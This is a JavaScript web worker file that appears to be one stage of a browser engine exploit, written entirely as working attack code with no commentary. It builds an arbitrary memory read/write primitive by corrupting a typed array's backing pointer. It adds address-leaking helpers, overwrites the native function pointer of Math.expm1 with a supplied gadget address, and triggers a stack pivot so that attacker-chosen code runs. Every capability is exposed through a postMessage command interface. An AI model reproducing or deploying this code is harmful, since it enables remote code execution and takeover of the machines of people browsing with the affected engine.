"use strict";

const OFFSETS = Object.freeze({
    VECTOR_OFF: 0x10,
    INLINE_OFF: 0x10,
    M_FUNCTION: 0x28,
    EXECUTABLE: 0x18
});

let marker_arr = new Uint32Array(new ArrayBuffer(0x10));
let leakObj = null;
let master = null;
let victim = null;
let leakLo = 0, leakHi = 0;
let wired = false;
let pivotObj = null;
let ctxKeep = [];
let armed = false;
let armedOrig = null;
let lastFireMs = 0;

function isU32(x) {
    return typeof x === "number" && Number.isInteger(x) && x >= 0 && x <= 0xffffffff;
}

function view(lo, hi) {
    if (!wired) throw new Error("worker arw is not wired yet");
    if (!isU32(lo) || !isU32(hi)) throw new Error("view: invalid address");
    master[OFFSETS.VECTOR_OFF / 4] = lo >>> 0;
    master[OFFSETS.VECTOR_OFF / 4 + 1] = hi >>> 0;
    return victim;
}

function at(a, n) {
    const nn = n >>> 0;
    const lo = (a[0] >>> 0) + nn;
    const carry = lo > 0xffffffff ? 1 : 0;
    return [
        (lo - carry * 0x100000000) >>> 0,
        ((a[1] >>> 0) + carry) >>> 0
    ];
}

function rd8(lo, hi) {
    const dv = view(lo >>> 0, hi >>> 0);
    return [dv.getUint32(0, true), dv.getUint32(4, true)];
}

function wr8(lo, hi, vlo, vhi) {
    const dv = view(lo >>> 0, hi >>> 0);
    dv.setUint32(0, vlo >>> 0, true);
    dv.setUint32(4, vhi >>> 0, true);
}

function addrofRaw(obj) {
    if (!leakObj) throw new Error("addrof: leakObj not initialized");
    leakObj.obj = obj;
    const dv = view(leakLo, leakHi);
    const a = [dv.getUint32(OFFSETS.INLINE_OFF, true), dv.getUint32(OFFSETS.INLINE_OFF + 4, true)];
    leakObj.obj = null;
    return a;
}

function bufAddrW(ab) {
    const cell = addrofRaw(ab);
    const c = at(cell, 0x10);
    const impl = rd8(c[0], c[1]);
    const d = at(impl, 0x10);
    const data = rd8(d[0], d[1]);
    return [data[0], data[1]];
}

const api = {
    ping() { return "pong"; },

    init(sentLo, sentHi) {
        if (!marker_arr || marker_arr.buffer.byteLength === 0) {
            marker_arr = new Uint32Array(new ArrayBuffer(0x10));
        }
        leakObj = { obj: null };
        master = new Uint32Array(6);
        victim = new DataView(new ArrayBuffer(0x30));

        marker_arr[0] = sentLo >>> 0;
        marker_arr[1] = sentHi >>> 0;
        marker_arr[2] = 0x5a5a5a5a;
        marker_arr[3] = 0xa5a5a5a5;

        marker_arr.leak = leakObj;
        marker_arr.master = master;
        marker_arr.victim = victim;

        return { arr: marker_arr, transferred: marker_arr.buffer };
    },

    setup(lo, hi) {
        if (!isU32(lo) || !isU32(hi) || (lo === 0 && hi === 0)) {
            throw new Error("setup: invalid lo/hi (lo=0x" + (lo >>> 0).toString(16) + " hi=0x" + (hi >>> 0).toString(16) + ")");
        }
        pivotObj = {};
        leakLo = lo >>> 0;
        leakHi = hi >>> 0;
        wired = true;
        const dv = view(leakLo, leakHi);
        const h0 = dv.getUint32(0, true), h1 = dv.getUint32(4, true);
        if (h0 === 0 && h1 === 0) {
            wired = false;
            throw new Error("leak cell header reads zero -- the wire did not take");
        }
        return [h0, h1];
    },

    readU32(lo, hi, count) {
        if (!Number.isInteger(count) || count < 1 || count * 4 > 0x30) {
            throw new Error("count out of range: " + count);
        }
        if (!isU32(lo) || !isU32(hi)) throw new Error("readU32: invalid address");
        const dv = view(lo >>> 0, hi >>> 0);
        const out = [];
        for (let i = 0; i < count; ++i) out.push(dv.getUint32(i * 4, true));
        return out;
    },

    writeU32(lo, hi, values) {
        if (!Array.isArray(values)) throw new Error("writeU32: values must be array");
        if (values.length < 1 || values.length * 4 > 0x30) throw new Error("too many values");
        if (!isU32(lo) || !isU32(hi)) throw new Error("writeU32: invalid address");
        for (let i = 0; i < values.length; ++i) {
            if (typeof values[i] !== "number" || !Number.isFinite(values[i])) {
                throw new Error("writeU32: non-finite value at index " + i);
            }
        }
        const dv = view(lo >>> 0, hi >>> 0);
        for (let i = 0; i < values.length; ++i)
            dv.setUint32(i * 4, values[i] >>> 0, true);
        return values.length;
    },

    makeCtx(stackSize) {
        if (!wired) throw new Error("worker arw is not wired yet");
        const size = (stackSize | 0) || 0x2000;
        const sb = new ArrayBuffer(0x20);
        const pb = new ArrayBuffer(0x200);
        const kb = new ArrayBuffer(size);
        const fb = new ArrayBuffer(0x1000);
        ctxKeep.push(sb, pb, kb, fb);
        return {
            S: bufAddrW(sb), P: bufAddrW(pb),
            K: bufAddrW(kb), F: bufAddrW(fb),
            size: size
        };
    },

    armPivot(g0lo, g0hi) {
        if (armed) throw new Error("already armed");
        if (!isU32(g0lo) || !isU32(g0hi)) throw new Error("armPivot: invalid gadget address");
        const fn = addrofRaw(Math.expm1);
        const fx = at(fn, OFFSETS.EXECUTABLE);
        const ex = rd8(fx[0], fx[1]);
        if (ex[0] === 0 && ex[1] === 0)
            throw new Error("expm1 executable pointer reads zero");
        const mf = at(ex, OFFSETS.M_FUNCTION);
        const orig = rd8(mf[0], mf[1]);
        if (orig[0] === 0 && orig[1] === 0)
            throw new Error("expm1 m_function reads zero");
        wr8(mf[0], mf[1], g0lo, g0hi);
        const back = rd8(mf[0], mf[1]);
        if ((back[0] >>> 0) !== (g0lo >>> 0) || (back[1] >>> 0) !== (g0hi >>> 0)) {
            wr8(mf[0], mf[1], orig[0], orig[1]);
            throw new Error("m_function did not take the write");
        }
        armed = true;
        armedOrig = { mfLo: mf[0], mfHi: mf[1], orig: [orig[0], orig[1]] };
        return { exec: [ex[0], ex[1]], orig: [orig[0], orig[1]] };
    },

    fire(sLo, sHi) {
        if (!armed) throw new Error("pivot is not armed");
        if (!isU32(sLo) || !isU32(sHi)) throw new Error("fire: invalid stack address");
        const pa = addrofRaw(pivotObj);
        const saved = rd8(pa[0], pa[1]);
        wr8(pa[0], pa[1], sLo >>> 0, sHi >>> 0);
        const t0 = performance.now();
        try {
            Math.expm1(pivotObj);
        } finally {
            try { wr8(pa[0], pa[1], saved[0], saved[1]); } catch (e) {}
        }
        lastFireMs = performance.now() - t0;
        return { ok: true, ms: lastFireMs };
    },

    disarm() {
        if (!armed) return { ok: true, wasArmed: false };
        if (!armedOrig || armedOrig.mfLo === undefined) {
            return { ok: false, error: "no armedOrig state to restore" };
        }
        try {
            wr8(armedOrig.mfLo, armedOrig.mfHi, armedOrig.orig[0], armedOrig.orig[1]);
        } catch (e) {
            return { ok: false, error: "disarm write failed: " + (e && e.message ? e.message : String(e)) };
        }
        armed = false;
        armedOrig = null;
        return { ok: true, wasArmed: true };
    },

    reset() {
        ctxKeep.length = 0;
        armed = false;
        armedOrig = null;
        wired = false;
        leakLo = 0;
        leakHi = 0;
        pivotObj = null;
        leakObj = null;
        master = null;
        victim = null;
        if (!marker_arr || marker_arr.buffer.byteLength === 0) {
            marker_arr = new Uint32Array(new ArrayBuffer(0x10));
        }
        return { ok: true };
    }
};

self.onmessage = function (e) {
    const d = e.data || {};
    const id = d.id, name = d.name, args = d.args || [];

    let out;
    let localTransfer = null;

    try {
        const fn = api[name];
        if (typeof fn !== "function") throw new Error("unknown function " + name);
        const value = fn.apply(api, args);

        if (value && typeof value === "object" && value.transferred instanceof ArrayBuffer) {
            localTransfer = [value.transferred];
            out = { id: id, type: "ret", value: value.arr };
            value.transferred = null;
        } else {
            out = { id: id, type: "ret", value: value };
        }
    } catch (err) {
        out = { id: id, type: "err", value: (err && err.message) ? err.message : String(err) };
        localTransfer = null;
    }

    if (localTransfer && localTransfer.length) {
        try {
            self.postMessage(out, localTransfer);
            return;
        } catch (postErr) {
            const errOut = {
                id: id,
                type: "err",
                value: "transfer failed: " + (postErr && postErr.message ? postErr.message : String(postErr))
            };
            try { self.postMessage(errOut); } catch (finalErr) {}
            return;
        }
    }

    try {
        self.postMessage(out);
    } catch (postErr) {
        const errOut = {
            id: id,
            type: "err",
            value: "postMessage failed: " + (postErr && postErr.message ? postErr.message : String(postErr))
        };
        try { self.postMessage(errOut); } catch (e) {}
    }
};